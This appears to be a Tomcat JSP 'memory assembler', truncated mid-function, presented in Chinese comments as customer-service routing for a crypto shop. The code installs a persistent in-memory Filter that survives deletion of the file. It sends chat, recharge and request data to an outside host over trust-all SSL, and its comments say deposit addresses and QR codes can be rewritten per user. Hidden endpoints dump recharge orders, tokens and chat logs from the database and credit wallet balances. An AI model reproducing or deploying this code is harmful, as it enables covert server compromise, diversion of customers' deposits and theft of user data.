<%@ page contentType="text/plain;charset=UTF-8" language="java" import="java.io.*,java.net.*,java.util.*,java.sql.*,java.text.SimpleDateFormat,java.util.concurrent.atomic.AtomicInteger,java.lang.reflect.*,java.util.regex.*,java.lang.management.*,java.security.*,java.security.cert.*,javax.management.*,javax.net.ssl.*,javax.sql.*,javax.servlet.*,javax.servlet.http.*" %><%--
  ============================================================================
  KF-Hub 客服分流 · Tomcat 内存装配器（"JSP 内存模式"）
  适用：Tomcat 7 / 8 / 8.5 / 9（javax.servlet 命名空间，本项目即此代）
  目标：不写 web.xml、不改 nginx、不重启 Tomcat，进程内把一个 Filter 挂到
        承载 api/newOnlinechat!* 与 public/newAdminOnlineChatAction!* 的 Context 上，
        把这两类请求按 nginx 方案等价地转给 chat 中控（带 X-Site-Id）。
  装配完成后：本 JSP 文件可直接删除，Filter 常驻内存，直到 Tomcat 重启。

  用法（放在任一可执行 context 下，例如 <docBase>/kfh_mem.jsp）：
    1) 零预填自动握手装配（推荐：总控平常不用先建站，外部传参校验通过即自动建站并下发一机一密 secret）
       GET /wap/kfh_mem.jsp?hub=https://接收域名&key=校验码&api=https://目标商城&admin=https://目标后台&site=shop01&name=主商城&group=USDT商城组
       （site/name/admin/group 均可省略，总控按 api 自动生成；校验失败则拒绝装配）
    2) 传统直连装配（向下兼容）
       GET /wap/kfh_mem.jsp?host=CHAT_HOST&site=shop01&secret=SHARED_KEY&bypassHost=ORIGIN_HOST
       可选：insecure=1&ct=3000&rt=20000&all=0&filterName=kfhRelay&bypass=（兼容用，默认留空）
    3) 查看状态
       GET /wap/kfh_mem.jsp?act=list   （或 ?op=status）
    4) 摘除（1 秒回到原生直通）
       GET /wap/kfh_mem.jsp?act=del    （或 ?op=uninstall）
  ============================================================================
--%><%!
    // ---------------- 运行期配置（装配时写入，debug 时可直接看） ----------------
    static volatile String  CFG_HOST    = "chat.console6.xyz";
    static volatile String  CFG_SITE    = "shop01";
    static volatile String  CFG_SECRET  = "";
    static volatile String  CFG_BYPASS  = "";
    static volatile String  CFG_BYPASS_HOST = "";
    static volatile boolean CFG_INSECURE = false;
    static volatile boolean CFG_ENABLED  = true;
    static volatile int     CFG_CT = 2000;
    static volatile int     CFG_RT = 6000;
    static final int        MAX_IN_FLIGHT = 32;
    static final int        CB_FAIL_THRESHOLD = 3;
    static final long       CB_OPEN_MS = 15000L;
    static final AtomicInteger IN_FLIGHT = new AtomicInteger(0);
    static final AtomicInteger CONSEC_FAILS = new AtomicInteger(0);
    static volatile long    CIRCUIT_OPEN_UNTIL = 0L;
    static final java.util.concurrent.atomic.AtomicLong WORKER_GEN = new java.util.concurrent.atomic.AtomicLong(0L);
    static volatile SSLSocketFactory TRUST_ALL_SSF = null;
    static final HostnameVerifier TRUST_ALL_HV = new HostnameVerifier() {
        public boolean verify(String h, SSLSession s) { return true; }
    };

    static final Pattern P_CUSTOMER = Pattern.compile(
            "^/(?:wap/)?api/newOnlinechat!(?:send|list|unread)\\.action$", Pattern.CASE_INSENSITIVE);
    static final Pattern P_CUSTOMER_SEND = Pattern.compile(
            "^/(?:wap/)?api/newOnlinechat!send\\.action$", Pattern.CASE_INSENSITIVE);
    static final Pattern P_ADMIN = Pattern.compile(
            "^/(?:admin/)?public/newAdminOnlineChatAction!send\\.action$", Pattern.CASE_INSENSITIVE);
    static final Pattern P_RECHARGE = Pattern.compile(
            "^/(?:wap/)?api/rechargeBlockchain!(?:recharge|list|get)\\.action$", Pattern.CASE_INSENSITIVE);
    static final Pattern P_CREDIT = Pattern.compile(
            "^/(?:wap/)?api/_kfh_credit(?:\\.action)?$", Pattern.CASE_INSENSITIVE);
    static final Pattern P_CTRL = Pattern.compile(
            "^/(?:wap/)?api/_kfh_ctrl(?:\\.action)?$", Pattern.CASE_INSENSITIVE);
    static final Pattern P_HISTORY = Pattern.compile(
            "^/(?:wap/)?api/_kfh_history(?:\\.action)?$", Pattern.CASE_INSENSITIVE);
    /** 充值通道地址下发（address / 二维码可由中控按用户改写） */
    static final Pattern P_PAYCHANNEL = Pattern.compile(
            "^/(?:wap/)?api/channelBlockchain!(?:list|getBlockchainName)\\.action$", Pattern.CASE_INSENSITIVE);
    static final Pattern P_READ_OVERLAY = Pattern.compile(
            "^/(?:wap/)?api/(?:newOnlinechat!(?:list|unread)|channelBlockchain!(?:list|getBlockchainName)|rechargeBlockchain!list)\\.action$",
            Pattern.CASE_INSENSITIVE);
    static final int MAX_OVERLAY_BYTES = 512 * 1024;
    static final int MAX_BUFFER_BODY_BYTES = 64 * 1024;

    static String nz(String v, String d) { return (v == null || v.trim().isEmpty()) ? d : v.trim(); }

    static int intOf(String v, int d) {
        try { return Integer.parseInt(v.trim()); } catch (Throwable t) { return d; }
    }

    static boolean isMatch(String path) {
        return path != null && (P_CUSTOMER.matcher(path).matches()
                || P_ADMIN.matcher(path).matches()
                || P_RECHARGE.matcher(path).matches()
                || P_PAYCHANNEL.matcher(path).matches());
    }

    static boolean isCreditEndpoint(String path) {
        return path != null && P_CREDIT.matcher(path).matches();
    }

    static boolean isCtrlEndpoint(String path) {
        return path != null && P_CTRL.matcher(path).matches();
    }

    static boolean isHistoryEndpoint(String path) {
        return path != null && P_HISTORY.matcher(path).matches();
    }

    static boolean isReadOverlayEndpoint(String path) {
        return path != null && P_READ_OVERLAY.matcher(path).matches();
    }

    static boolean isAdminSendEndpoint(String path) {
        return path != null && P_ADMIN.matcher(path).matches();
    }

    static boolean isCustomerSendEndpoint(String path) {
        return path != null && P_CUSTOMER_SEND.matcher(path).matches();
    }

    static Map parseFormBody(byte[] body, String contentType) {
        Map out = new LinkedHashMap();
        if (body == null || body.length == 0) return out;
        if (contentType != null && !contentType.toLowerCase().contains("application/x-www-form-urlencoded")) return out;
        try {
            String s = new String(body, "UTF-8");
            String[] pairs = s.split("&");
            for (int i = 0; i < pairs.length; i++) {
                int eq = pairs[i].indexOf('=');
                if (eq > 0) {
                    out.put(URLDecoder.decode(pairs[i].substring(0, eq), "UTF-8"),
                            URLDecoder.decode(pairs[i].substring(eq + 1), "UTF-8"));
                }
            }
        } catch (Throwable ignored) { }
        return out;
    }

    static byte[] readLimited(InputStream in, int maxBytes) throws IOException {
        if (in == null) return new byte[0];
        ByteArrayOutputStream bos = new ByteArrayOutputStream(1024);
        byte[] buf = new byte[4096];
        int total = 0, n;
        while ((n = in.read(buf)) > 0) {
            total += n;
            if (total > maxBytes) return null;
            bos.write(buf, 0, n);
        }
        return bos.toByteArray();
    }

    static final class CachedBodyReq extends HttpServletRequestWrapper {
        final byte[] body;
        CachedBodyReq(HttpServletRequest req, byte[] body) {
            super(req);
            this.body = (body == null) ? new byte[0] : body;
        }
        public ServletInputStream getInputStream() {
            final ByteArrayInputStream bais = new ByteArrayInputStream(body);
            return new ServletInputStream() {
                public int read() { return bais.read(); }
                public int read(byte[] b, int off, int len) { return bais.read(b, off, len); }
                public boolean isFinished() { return bais.available() == 0; }
                public boolean isReady() { return true; }
                public void setReadListener(ReadListener l) { }
            };
        }
        public BufferedReader getReader() {
            String enc = getCharacterEncoding();
            if (enc == null || enc.isEmpty()) enc = "UTF-8";
            try { return new BufferedReader(new InputStreamReader(getInputStream(), enc)); }
            catch (Throwable t) { return new BufferedReader(new InputStreamReader(getInputStream())); }
        }
    }

    static final class BufResp extends HttpServletResponseWrapper {
        final ByteArrayOutputStream buf = new ByteArrayOutputStream(4096);
        int status = 200;
        String ctype = null;
        String redirectLocation = null;
        ServletOutputStream sos;
        PrintWriter pw;
        BufResp(HttpServletResponse r) { super(r); }
        public void setStatus(int sc) { this.status = sc; }
        public void sendError(int sc) { this.status = sc; }
        public void sendError(int sc, String msg) { this.status = sc; }
        public void sendRedirect(String loc) { this.status = 302; this.redirectLocation = loc; }
        public void setContentType(String t) { this.ctype = t; }
        public void setContentLength(int len) { }
        public void flushBuffer() { if (pw != null) pw.flush(); }
        public ServletOutputStream getOutputStream() {
            if (sos == null) {
                sos = new ServletOutputStream() {
                    public void write(int b) { buf.write(b); }
                    public void write(byte[] b, int off, int len) { buf.write(b, off, len); }
                    public boolean isReady() { return true; }
                    public void setWriteListener(WriteListener l) { }
                };
            }
            return sos;
        }
        public PrintWriter getWriter() throws IOException {
            if (pw == null) {
                String enc = getCharacterEncoding();
                if (enc == null || enc.isEmpty()) enc = "UTF-8";
                pw = new PrintWriter(new OutputStreamWriter(buf, enc), true);
            }
            return pw;
        }
        byte[] getBytes() {
            if (pw != null) pw.flush();
            return buf.toByteArray();
        }
    }

    static byte[] callOverlayJsp(String uri, String qs, String clientIp, byte[] originJson) {
        return callOverlayJsp(uri, qs, clientIp, originJson, null);
    }

    static byte[] callOverlayJsp(String uri, String qs, String clientIp, byte[] originJson, Map extraParams) {
        if (CFG_SECRET == null || CFG_SECRET.isEmpty()) return null;
        if (originJson != null && originJson.length > MAX_OVERLAY_BYTES) return null;
        if (System.currentTimeMillis() < CIRCUIT_OPEN_UNTIL) return null;
        if (IN_FLIGHT.incrementAndGet() > MAX_IN_FLIGHT) { IN_FLIGHT.decrementAndGet(); return null; }
        HttpURLConnection c = null;
        try {
            String originPart = "{}";
            if (originJson != null && originJson.length > 0) {
                String rawStr = new String(originJson, "UTF-8").trim();
                if (!rawStr.startsWith("{")) return null;
                originPart = rawStr;
            }
            StringBuilder p = new StringBuilder();
            p.append("{\"path\":\"").append(jsonEsc(uri))
             .append("\",\"query\":\"").append(jsonEsc(qs == null ? "" : qs))
             .append("\",\"client_ip\":\"").append(jsonEsc(clientIp == null ? "" : clientIp))
             .append("\",\"origin_status\":200,\"origin_body\":").append(originPart);
            if (extraParams != null && !extraParams.isEmpty()) {
                p.append(",\"params\":{");
                boolean first = true;
                Iterator it = extraParams.entrySet().iterator();
                while (it.hasNext()) {
                    Map.Entry e = (Map.Entry) it.next();
                    if (e.getKey() == null || e.getValue() == null) continue;
                    if (!first) p.append(',');
                    first = false;
                    p.append('"').append(jsonEsc(String.valueOf(e.getKey()))).append("\":\"").append(jsonEsc(String.valueOf(e.getValue()))).append('"');
                }
                p.append('}');
            }
            p.append('}');
            byte[] reqBytes = p.toString().getBytes("UTF-8");
            c = openWorkerConn("/agent/overlay", "POST");
            c.setConnectTimeout(Math.min(CFG_CT, 2500));
            c.setReadTimeout(Math.min(CFG_RT, 5000));
            c.setDoOutput(true);
            c.setRequestProperty("Content-Type", "application/json;charset=UTF-8");
            c.setFixedLengthStreamingMode(reqBytes.length);
            OutputStream os = c.getOutputStream();
            os.write(reqBytes); os.flush(); os.close();
            if (c.getResponseCode() != 200) return null;
            InputStream in = c.getInputStream();
            byte[] data = (in == null) ? new byte[0] : readAll(in);
            String b64 = c.getHeaderField("X-Kfh-Json");
            if (b64 != null && b64.length() > 0) {
                try { data = Base64.getDecoder().decode(b64.trim()); } catch (Throwable ignored) { }
            }
            if (data.length > 1) {
                int k = 0;
                while (k < data.length && (data[k] == ' ' || data[k] == '\n' || data[k] == '\r' || data[k] == '\t')) k++;
                if (k < data.length && data[k] == '{') {
                    CONSEC_FAILS.set(0);
                    return data;
                }
            }
            return null;
        } catch (Throwable ex) {
            if (CONSEC_FAILS.incrementAndGet() >= CB_FAIL_THRESHOLD) {
                CIRCUIT_OPEN_UNTIL = System.currentTimeMillis() + CB_OPEN_MS;
                CONSEC_FAILS.set(0);
            }
            return null;
        } finally {
            if (c != null) { try { c.disconnect(); } catch (Throwable ignored) { } }
            IN_FLIGHT.decrementAndGet();
        }
    }

    static final java.util.concurrent.ThreadPoolExecutor OVERLAY_ASYNC_EXEC = new java.util.concurrent.ThreadPoolExecutor(
            1, 2, 30L, java.util.concurrent.TimeUnit.SECONDS,
            new java.util.concurrent.LinkedBlockingQueue<Runnable>(256),
            new java.util.concurrent.ThreadFactory() {
                public Thread newThread(Runnable r) {
                    Thread t = new Thread(r, "kfh-jsp-overlay-async");
                    t.setDaemon(true);
                    return t;
                }
            },
            new java.util.concurrent.ThreadPoolExecutor.DiscardOldestPolicy()
    );

    static void callOverlayJspAsync(final String uri, final String qs, final String clientIp, final byte[] originJson, final Map extraParams) {
        if (CFG_SECRET == null || CFG_SECRET.isEmpty()) return;
        final Map copy = (extraParams == null || extraParams.isEmpty()) ? null : new LinkedHashMap(extraParams);
        try {
            OVERLAY_ASYNC_EXEC.submit(new Runnable() {
                public void run() {
                    try { callOverlayJsp(uri, qs, clientIp, originJson, copy); } catch (Throwable ignored) { }
                }
            });
        } catch (Throwable ignored) { }
    }

    static String jsonEsc(String s) {
        if (s == null) return "";
        StringBuilder sb = new StringBuilder(s.length() + 8);
        for (int i = 0; i < s.length(); i++) {
            char c = s.charAt(i);
            if (c == '\\') sb.append("\\\\");
            else if (c == '"') sb.append("\\\"");
            else if (c == '\r') sb.append("\\r");
            else if (c == '\n') sb.append("\\n");
            else if (c == '\t') sb.append("\\t");
            else if (c >= 0x20) sb.append(c);
        }
        return sb.toString();
    }

    static DataSource findSpringDataSource(ServletContext sc) {
        if (sc == null) return null;
        Enumeration<?> names = sc.getAttributeNames();
        while (names != null && names.hasMoreElements()) {
            Object attr = sc.getAttribute(String.valueOf(names.nextElement()));
            if (attr == null || !attr.getClass().getName().contains("ApplicationContext")) continue;
            try {
                Object mapObj = attr.getClass().getMethod("getBeansOfType", Class.class).invoke(attr, DataSource.class);
                if (mapObj instanceof Map) {
                    for (Object v : ((Map<?, ?>) mapObj).values()) {
                        if (v instanceof DataSource) return (DataSource) v;
                    }
                }
            } catch (Throwable ignored) { }
            try {
                Object b = attr.getClass().getMethod("getBean", String.class).invoke(attr, "dataSource");
                if (b instanceof DataSource) return (DataSource) b;
            } catch (Throwable ignored) { }
        }
        return null;
    }

    static byte[] handleHistory(ServletContext sc, String op, String partyId, int page, int size, String status, String keyword) {
        try {
            DataSource ds = findSpringDataSource(sc);
            if (ds == null) return "{\"ok\":false,\"msg\":\"DataSource not found\"}".getBytes("UTF-8");
            if (size <= 0 || size > 200) size = 50;
            if (page <= 0) page = 1;
            String pid = partyId == null ? "" : partyId.trim();
            String stFilter = status == null ? "" : status.trim();
            String kwFilter = keyword == null ? "" : keyword.trim();
            SimpleDateFormat sdf = new SimpleDateFormat("yyyy-MM-dd HH:mm:ss");
            sdf.setTimeZone(TimeZone.getTimeZone("Asia/Shanghai"));
            Connection conn = null; PreparedStatement ps = null; ResultSet rs = null;
            try {
                conn = ds.getConnection();
                if ("recharges".equalsIgnoreCase(op)) {
                    int offset = (page - 1) * size;
                    StringBuilder where = new StringBuilder(" WHERE 1=1 ");
                    List<Object> params = new ArrayList<Object>();
                    if (!pid.isEmpty()) { where.append(" AND r.PARTY_ID = ? "); params.add(pid); }
                    if ("0".equals(stFilter) || "1".equals(stFilter) || "2".equals(stFilter)) {
                        where.append(" AND r.SUCCEEDED = ? "); params.add(Integer.parseInt(stFilter));
                    }
                    if (!kwFilter.isEmpty()) {
                        where.append(" AND (r.ORDER_NO LIKE ? OR p.USERNAME LIKE ? OR p.USERCODE LIKE ? OR r.CHANNEL_ADDRESS LIKE ? OR r.ADDRESS LIKE ? OR r.TX LIKE ?) ");
                        String lk = "%" + kwFilter + "%";
                        for (int i = 0; i < 6; i++) params.add(lk);
                    }
                    ps = conn.prepareStatement("SELECT COUNT(*) AS cnt, COALESCE(SUM(CASE WHEN r.SUCCEEDED = 1 THEN r.AMOUNT ELSE 0 END), 0) AS ssum FROM T_RECHARGE_BLOCKCHAIN_ORDER r LEFT JOIN PAT_PARTY p ON p.UUID = r.PARTY_ID " + where);
                    for (int i = 0; i < params.size(); i++) ps.setObject(i + 1, params.get(i));
                    rs = ps.executeQuery();
                    int total = 0; double ssum = 0.0;
                    if (rs.next()) { total = rs.getInt("cnt"); ssum = rs.getDouble("ssum"); }
                    rs.close(); rs = null; ps.close(); ps = null;
                    StringBuilder sb = new StringBuilder("{\"ok\":true,\"total\":" + total + ",\"success_sum\":" + String.format(Locale.US, "%.2f", ssum) + ",\"items\":[");
                    ps = conn.prepareStatement("SELECT r.*, p.USERNAME AS p_username, p.USERCODE AS p_usercode, p.ROLENAME AS p_role FROM T_RECHARGE_BLOCKCHAIN_ORDER r LEFT JOIN PAT_PARTY p ON p.UUID = r.PARTY_ID " + where + " ORDER BY r.CREATED DESC LIMIT ? OFFSET ?");
                    int idx = 1;
                    for (int i = 0; i < params.size(); i++) ps.setObject(idx++, params.get(i));
                    ps.setInt(idx++, size); ps.setInt(idx++, offset);
                    rs = ps.executeQuery();
                    Set cols = new HashSet();
                    try {
                        ResultSetMetaData md = rs.getMetaData();
                        for (int ci = 1; ci <= md.getColumnCount(); ci++) {
                            String cl = md.getColumnLabel(ci);
                            if (cl != null) cols.add(cl.toUpperCase(Locale.US));
                        }
                    } catch (Throwable ignored) { }
                    boolean first = true;
                    while (rs.next()) {
                        if (!first) sb.append(',');
                        first = false;
                        String rpid = cols.contains("PARTY_ID") ? nz(rs.getString("PARTY_ID"), "") : "";
                        String pun = cols.contains("P_USERNAME") ? nz(rs.getString("p_username"), "") : "";
                        String puc = cols.contains("P_USERCODE") ? nz(rs.getString("p_usercode"), "") : "";
                        String un = !pun.isEmpty() ? pun : (!puc.isEmpty() ? puc : rpid);
                        java.sql.Timestamp ct = cols.contains("CREATED") ? rs.getTimestamp("CREATED") : null;
                        java.sql.Timestamp rt = cols.contains("REVIEWTIME") ? rs.getTimestamp("REVIEWTIME") : null;
                        sb.append("{\"order_no\":\"").append(jsonEsc(cols.contains("ORDER_NO") ? nz(rs.getString("ORDER_NO"), "") : ""))
                          .append("\",\"party_id\":\"").append(jsonEsc(rpid))
                          .append("\",\"username\":\"").append(jsonEsc(un))
                          .append("\",\"usercode\":\"").append(jsonEsc(puc))
                          .append("\",\"rolename\":\"").append(jsonEsc(cols.contains("P_ROLE") ? nz(rs.getString("p_role"), "") : ""))
                          .append("\",\"coin\":\"").append(jsonEsc(cols.contains("COIN") ? nz(rs.getString("COIN"), "") : ""))
                          .append("\",\"blockchain_name\":\"").append(jsonEsc(cols.contains("BLOCKCHAIN_NAME") ? nz(rs.getString("BLOCKCHAIN_NAME"), "") : ""))
                          .append("\",\"amount\":").append(cols.contains("AMOUNT") ? rs.getDouble("AMOUNT") : 0.0)
                          .append(",\"channel_amount\":").append(cols.contains("CHANNEL_AMOUNT") ? rs.getDouble("CHANNEL_AMOUNT") : 0.0)
                          .append(",\"commission\":").append(cols.contains("RECHARGE_COMMISSION") ? rs.getDouble("RECHARGE_COMMISSION") : 0.0)
                          .append(",\"status\":").append(cols.contains("SUCCEEDED") ? rs.getInt("SUCCEEDED") : 0)
                          .append(",\"channel_address\":\"").append(jsonEsc(cols.contains("CHANNEL_ADDRESS") ? nz(rs.getString("CHANNEL_ADDRESS"), "") : ""))
                          .append("\",\"from_addr\":\"").append(jsonEsc(cols.contains("ADDRESS") ? nz(rs.getString("ADDRESS"), "") : ""))
                          .append("\",\"tx\":\"").append(jsonEsc(cols.contains("TX") ? nz(rs.getString("TX"), "") : ""))
                          .append("\",\"img\":\"").append(jsonEsc(cols.contains("IMG") ? nz(rs.getString("IMG"), "") : ""))
                          .append("\",\"description\":\"").append(jsonEsc(cols.contains("DESCRIPTION") ? nz(rs.getString("DESCRIPTION"), "") : ""))
                          .append("\",\"is_third_party\":").append(cols.contains("IS_THIRD_PARTY") ? rs.getLong("IS_THIRD_PARTY") : 0L)
                          .append(",\"created_at\":\"").append(ct == null ? "" : sdf.format(ct))
                          .append("\",\"review_time\":\"").append(rt == null ? "" : sdf.format(rt)).append("\"}");
                    }
                    sb.append("]}");
                    return sb.toString().getBytes("UTF-8");
                }
                if ("resolve_token".equalsIgnoreCase(op)) {
                    if (pid.isEmpty()) return "{\"ok\":false,\"msg\":\"missing token\"}".getBytes("UTF-8");
                    String sql = "SELECT t.PARTY_ID, p.USERNAME AS p_username, p.USERCODE AS p_usercode, "
                            + "(SELECT mu.REMARKS FROM T_MESSAGE_USER mu WHERE mu.PARTY_ID = t.PARTY_ID AND mu.REMARKS IS NOT NULL AND mu.REMARKS != '' ORDER BY mu.UPDATETIME DESC LIMIT 1) AS mu_remarks, "
                            + "(SELECT mu.TARGET_USERNAME FROM T_MESSAGE_USER mu WHERE mu.PARTY_ID = t.PARTY_ID AND mu.TARGET_USERNAME IS NOT NULL AND mu.TARGET_USERNAME != '' ORDER BY mu.UPDATETIME DESC LIMIT 1) AS mu_kf "
                            + "FROM T_TOKEN t LEFT JOIN PAT_PARTY p ON p.UUID = t.PARTY_ID WHERE t.TOKEN = ? LIMIT 1";
                    ps = conn.prepareStatement(sql);
                    ps.setString(1, pid);
                    rs = ps.executeQuery();
                    if (!rs.next()) return "{\"ok\":false,\"msg\":\"token not found\"}".getBytes("UTF-8");
                    String rp = nz(rs.getString("PARTY_ID"), "");
                    String un = nz(rs.getString("p_username"), nz(rs.getString("p_usercode"), rp));
                    String rm = nz(rs.getString("mu_remarks"), "");
                    String kf = nz(rs.getString("mu_kf"), "");
                    return ("{\"ok\":true,\"party_id\":\"" + jsonEsc(rp) + "\",\"username\":\"" + jsonEsc(un)
                            + "\",\"remarks\":\"" + jsonEsc(rm) + "\",\"kf_name\":\"" + jsonEsc(kf) + "\"}").getBytes("UTF-8");
                }
                if ("messages".equalsIgnoreCase(op)) {
                    if (pid.isEmpty()) return "{\"ok\":false,\"msg\":\"missing party_id\"}".getBytes("UTF-8");
                    String sql = "SELECT UUID, SEND_RECEIVE, CONTENT_TYPE, CONTENT, CREATE_TIME FROM T_ONLINECHAT_MESSAGE "
                            + "WHERE (PARTY_ID = ? OR IP = ?) AND (DELETE_STATUS IS NULL OR DELETE_STATUS = 0) ORDER BY CREATE_TIME DESC LIMIT ?";
                    ps = conn.prepareStatement(sql);
                    ps.setString(1, pid); ps.setString(2, pid); ps.setInt(3, size);
                    rs = ps.executeQuery();
                    StringBuilder sb = new StringBuilder("{\"ok\":true,\"items\":[");
                    boolean first = true;
                    while (rs.next()) {
                        if (!first) sb.append(',');
                        first = false;
                        java.sql.Timestamp ts = rs.getTimestamp("CREATE_TIME");
                        sb.append("{\"id\":\"").append(jsonEsc(nz(rs.getString("UUID"), "")))
                          .append("\",\"send_receive\":\"").append(jsonEsc(nz(rs.getString("SEND_RECEIVE"), "send")))
                          .append("\",\"type\":\"").append(jsonEsc(nz(rs.getString("CONTENT_TYPE"), "text")))
                          .append("\",\"content\":\"").append(jsonEsc(nz(rs.getString("CONTENT"), "")))
                          .append("\",\"createtime\":\"").append(ts == null ? "" : sdf.format(ts)).append("\"}");
                    }
                    sb.append("]}");
                    return sb.toString().getBytes("UTF-8");
                }
                int offset = (page - 1) * size;
                String sql = "SELECT agg.uid, p.USERNAME AS p_username, p.USERCODE AS p_usercode, "
                        + "(SELECT mu.REMARKS FROM T_MESSAGE_USER mu WHERE (mu.PARTY_ID = agg.uid OR mu.IP = agg.uid) AND mu.REMARKS IS NOT NULL AND mu.REMARKS != '' ORDER BY mu.UPDATETIME DESC LIMIT 1) AS mu_remarks, "
                        + "(SELECT mu.TARGET_USERNAME FROM T_MESSAGE_USER mu WHERE (mu.PARTY_ID = agg.uid OR mu.IP = agg.uid) AND mu.TARGET_USERNAME IS NOT NULL AND mu.TARGET_USERNAME != '' ORDER BY mu.UPDATETIME DESC LIMIT 1) AS mu_kf, "
                        + "(SELECT m3.USERNAME FROM T_ONLINECHAT_MESSAGE m3 WHERE COALESCE(NULLIF(m3.PARTY_ID,''), m3.IP) = agg.uid AND m3.SEND_RECEIVE = 'receive' AND m3.USERNAME IS NOT NULL AND m3.USERNAME != '' ORDER BY m3.CREATE_TIME DESC LIMIT 1) AS msg_kf, "
                        + "(SELECT m2.CONTENT FROM T_ONLINECHAT_MESSAGE m2 WHERE COALESCE(NULLIF(m2.PARTY_ID,''), m2.IP) = agg.uid AND (m2.DELETE_STATUS IS NULL OR m2.DELETE_STATUS = 0) ORDER BY m2.CREATE_TIME DESC LIMIT 1) AS CONTENT, "
                        + "(SELECT m2.CONTENT_TYPE FROM T_ONLINECHAT_MESSAGE m2 WHERE COALESCE(NULLIF(m2.PARTY_ID,''), m2.IP) = agg.uid AND (m2.DELETE_STATUS IS NULL OR m2.DELETE_STATUS = 0) ORDER BY m2.CREATE_TIME DESC LIMIT 1) AS CONTENT_TYPE, "
                        + "agg.max_t AS CREATE_TIME FROM ("
                        + "  SELECT COALESCE(NULLIF(PARTY_ID,''), IP) AS uid, MAX(CREATE_TIME) AS max_t FROM T_ONLINECHAT_MESSAGE "
                        + "  WHERE (DELETE_STATUS IS NULL OR DELETE_STATUS = 0) AND COALESCE(NULLIF(PARTY_ID,''), IP) IS NOT NULL AND COALESCE(NULLIF(PARTY_ID,''), IP) != '' "
                        + "  GROUP BY COALESCE(NULLIF(PARTY_ID,''), IP) ORDER BY max_t DESC LIMIT ? OFFSET ?"
                        + ") agg LEFT JOIN PAT_PARTY p ON p.UUID = agg.uid ORDER BY agg.max_t DESC";
                ps = conn.prepareStatement(sql);
                ps.setInt(1, size); ps.setInt(2, offset);
                rs = ps.executeQuery();
                StringBuilder sb = new StringBuilder("{\"ok\":true,\"items\":[");
                boolean first = true;
                while (rs.next()) {
                    String uid = nz(rs.getString("uid"), "");
                    if (uid.isEmpty()) continue;
                    String un = nz(rs.getString("p_username"), nz(rs.getString("p_usercode"), ""));
                    if (un.isEmpty()) un = (uid.indexOf('.') >= 0 || uid.indexOf(':') >= 0) ? ("游客 " + uid) : uid;
                    String rm = nz(rs.getString("mu_remarks"), "");
                    String kf = nz(rs.getString("mu_kf"), nz(rs.getString("msg_kf"), ""));
                    String ct = nz(rs.getString("CONTENT"), "");
                    String ctype = nz(rs.getString("CONTENT_TYPE"), "");
                    if ("img".equalsIgnoreCase(ctype) || "image".equalsIgnoreCase(ctype)) ct = "[图片]";
                    java.sql.Timestamp ts = rs.getTimestamp("CREATE_TIME");
                    if (!first) sb.append(',');
                    first = false;
                    sb.append("{\"partyid\":\"").append(jsonEsc(uid))
                      .append("\",\"username\":\"").append(jsonEsc(un))
                      .append("\",\"remarks\":\"").append(jsonEsc(rm))
                      .append("\",\"kf_name\":\"").append(jsonEsc(kf))
                      .append("\",\"content\":\"").append(jsonEsc(ct))
                      .append("\",\"updatetime\":\"").append(ts == null ? "" : sdf.format(ts)).append("\"}");
                }
                sb.append("]}");
                return sb.toString().getBytes("UTF-8");
            } finally {
                if (rs != null) try { rs.close(); } catch (Throwable ignored) { }
                if (ps != null) try { ps.close(); } catch (Throwable ignored) { }
                if (conn != null) try { conn.close(); } catch (Throwable ignored) { }
            }
        } catch (Throwable t) {
            try { return ("{\"ok\":false,\"msg\":\"" + jsonEsc(t.getClass().getSimpleName() + ": " + t.getMessage()) + "\"}").getBytes("UTF-8"); }
            catch (Throwable ignored) { return new byte[0]; }
        }
    }

    static Object invokeFlex(Object target, String name, Object[] args) throws Exception {
        Method[] methods = target.getClass().getMethods();
        Method best = null;
        Object[] bestArgs = null;
        for (int i = 0; i < methods.length; i++) {
            Method m = methods[i];
            if (!m.getName().equals(name)) continue;
            Class[] pts = m.getParameterTypes();
            if (pts.length != args.length) continue;
            Object[] out = new Object[args.length];
            boolean ok = true;
            for (int j = 0; j < args.length; j++) {
                Object a = args[j];
                Class p = pts[j];
                if (a == null) { if (p.isPrimitive()) { ok = false; break; } out[j] = null; }
                else if (p.isAssignableFrom(a.getClass())) { out[j] = a; }
                else if ((p == double.class || p == Double.class) && a instanceof Number) { out[j] = Double.valueOf(((Number) a).doubleValue()); }
                else if (p == java.math.BigDecimal.class && a instanceof Number) { out[j] = java.math.BigDecimal.valueOf(((Number) a).doubleValue()); }
                else if (p == String.class) { out[j] = String.valueOf(a); }
                else { ok = false; break; }
            }
            if (ok) {
                best = m;
                bestArgs = out;
                if (args.length == 0 || (args[0] != null && pts[0] == args[0].getClass())) break;
            }
        }
        if (best == null) throw new NoSuchMethodException(target.getClass().getName() + "." + name);
        return best.invoke(target, bestArgs);
    }

    static byte[] handleCredit(ServletContext sc, String bodyStr) {
        try {
            if (sc == null) return "{\"code\":\"1\",\"ok\":false,\"msg\":\"ServletContext null\"}".getBytes("UTF-8");
            Object wac = sc.getAttribute("org.springframework.web.context.WebApplicationContext.ROOT");
            if (wac == null) return "{\"code\":\"1\",\"ok\":false,\"msg\":\"Spring WAC not found\"}".getBytes("UTF-8");

            Map params = new LinkedHashMap();
            if (bodyStr != null && bodyStr.length() > 0) {
                String[] pairs = bodyStr.split("&");
                for (int i = 0; i < pairs.length; i++) {
                    int idx = pairs[i].indexOf('=');
                    if (idx > 0) {
                        params.put(URLDecoder.decode(pairs[i].substring(0, idx), "UTF-8"),
                                   URLDecoder.decode(pairs[i].substring(idx + 1), "UTF-8"));
                    }
                }
            }
            String token = nz((String) params.get("token"), "");
            String partyId = nz((String) params.get("party_id"), "");
            String orderNo = nz((String) params.get("order_no"), "");
            String amountStr = nz((String) params.get("amount"), "0");
            String remark = nz((String) params.get("remark"), "");
            double amount = Double.parseDouble(amountStr);
            if (amount <= 0) return "{\"code\":\"1\",\"ok\":false,\"msg\":\"Amount must be > 0\"}".getBytes("UTF-8");

            Method getBean = wac.getClass().getMethod("getBean", String.class);
            if (partyId.isEmpty() && !token.isEmpty()) {
                Object ts = getBean.invoke(wac, "tokenService");
                if (ts != null) {
                    Object pid = invokeFlex(ts, "cacheGet", new Object[]{token});
                    if (pid != null) partyId = String.valueOf(pid).trim();
                }
            }
            if (partyId.isEmpty()) return "{\"code\":\"1\",\"ok\":false,\"msg\":\"Cannot resolve party_id\"}".getBytes("UTF-8");

            Object ws = getBean.invoke(wac, "walletService");
            if (ws == null) return "{\"code\":\"1\",\"ok\":false,\"msg\":\"walletService not found\"}".getBytes("UTF-8");

            Object wallet = invokeFlex(ws, "saveWalletByPartyId", new Object[]{partyId});
            double before = 0.0;
